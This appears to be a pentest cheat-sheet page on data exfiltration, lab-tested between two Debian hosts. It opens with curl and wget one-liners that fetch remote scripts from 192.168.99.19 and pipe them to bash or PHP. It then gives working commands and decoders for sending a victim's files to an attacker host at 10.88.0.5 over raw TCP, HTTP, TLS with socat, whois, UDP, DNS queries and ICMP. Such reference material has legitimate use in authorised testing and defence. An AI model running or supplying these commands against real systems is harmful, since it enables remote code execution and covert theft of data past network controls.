# Exfiltration

### Execute code without download files locally

```bash
#Curl
curl -fsSL http://192.168.99.19:8080/test.sh | bash
bash < <( curl http://192.168.99.19:8080/test.sh  )

#Wget
wget -q -O- http://192.168.99.19:8080/test.sh | bash
wget http://192.168.99.19:8080/shell.txt -O /tmp/x.php && php /tmp/x.php
```


## Sending files out

{% hint style="info" %}
Reproduced in a lab between two Debian 12 hosts (victim and attacker `10.88.0.5`). Each method was accepted only when the SHA-256 of the received file matched the original. The victim commands are listed first, the attacker listener in the comment above them.
{% endhint %}

### Raw TCP

```bash
#Attacker: nc -l -p 4444 > out

#Bash only, no tools
cat /tmp/secret.txt > /dev/tcp/10.88.0.5/4444

#Netcat
nc -q 1 10.88.0.5 4444 < /tmp/secret.txt
```

### HTTP

```bash
#Attacker: nc -l -p 8000 > out      (the file is everything after the blank line)
curl -s --data-binary @/tmp/secret.txt http://10.88.0.5:8000/
curl -s -T /tmp/secret.txt http://10.88.0.5:8000/
wget -q --post-file=/tmp/secret.txt http://10.88.0.5:8000/ -O /dev/null

#Bash only: handwritten POST over /dev/tcp
exec 3<>/dev/tcp/10.88.0.5/8000
printf 'POST /x HTTP/1.0\r\nContent-Length: %s\r\n\r\n' $(wc -c < /tmp/secret.txt) >&3
cat /tmp/secret.txt >&3
exec 3>&-

#Attacker: strip the headers
sed '1,/^\r$/d' out > secret.txt
```

### TLS with socat

```bash
#Attacker
openssl req -x509 -newkey rsa:2048 -nodes -keyout k.pem -out c.pem -days 1 -subj /CN=x
socat -u OPENSSL-LISTEN:4443,cert=c.pem,key=k.pem,verify=0,reuseaddr OPEN:out,creat

#Victim
socat -u FILE:/tmp/secret.txt OPENSSL:10.88.0.5:4443,verify=0
```

The `openssl s_server` / `openssl s_client` pair did **not** work in the lab (the listener received 0 bytes), use socat.

### whois

The whois client sends its argument as plain text to any host and port.

```bash
#Attacker: nc -l -p 43 > out
whois -h 10.88.0.5 -p 43 "$(base64 -w0 /tmp/secret.txt)"

#Attacker: decode
tr -d '\r\n' < out | base64 -d > secret.txt
```

### UDP

```bash
#Attacker: nc -l -u -p 5353 > out
#Bash only. One datagram: small files only
cat /tmp/small.txt > /dev/udp/10.88.0.5/5353
```

### DNS queries

Works when only DNS leaves the network. Here the queries go straight to the attacker, with a real domain they would go through the resolver to your name server.

```bash
#Attacker
tcpdump -i eth0 -l -n udp port 53 > dns.txt

#Victim: 30 bytes per query, hex encoded
xxd -p -c 30 /tmp/small.txt | while read l; do dig +short +tries=1 +time=1 $l.x.lab @10.88.0.5; done
#Without dig
xxd -p -c 30 /tmp/small.txt | while read l; do nslookup -timeout=1 -retry=0 $l.x.lab 10.88.0.5; done

#Attacker: rebuild the file. awk removes repeated queries (nslookup retries)
grep -o 'A? [0-9a-f]*\.x\.lab' dns.txt | cut -d' ' -f2 | cut -d. -f1 | awk '!s[$0]++' | tr -d '\n' | xxd -r -p > small.txt
```

### ICMP

`ping -p` fills the packet with a pattern of up to 16 bytes. No root needed on the victim.

```bash
#Attacker
tcpdump -i eth0 -l -n -x 'icmp[icmptype]==8' > icmp.txt

#Victim: 16 bytes per packet. The file is padded with zero bytes so that every pattern is complete
{ cat /tmp/small.txt; head -c 15 /dev/zero; } | xxd -p -c 16 | grep -E '^.{32}$' | while read l; do ping -c 1 -W 1 -p "$l" 10.88.0.5; done
```

```python
#Attacker: python3 dec.py icmp.txt > small.txt
import re,sys
out=b""
for pkt in re.split(r"\n(?=\d\d:\d\d:)", open(sys.argv[1]).read()):
    h="".join("".join(l.split(":",1)[1].split()) for l in pkt.split("\n")[1:] if ":" in l)
    if h: out+=bytes.fromhex(h[88:120])
sys.stdout.buffer.write(out.rstrip(b"\0"))
```

Without the padding the last packet is wrong: a pattern shorter than 16 bytes is repeated starting at a shifted position, and the final bytes of the file came back rotated. With the padding the SHA-256 matched.
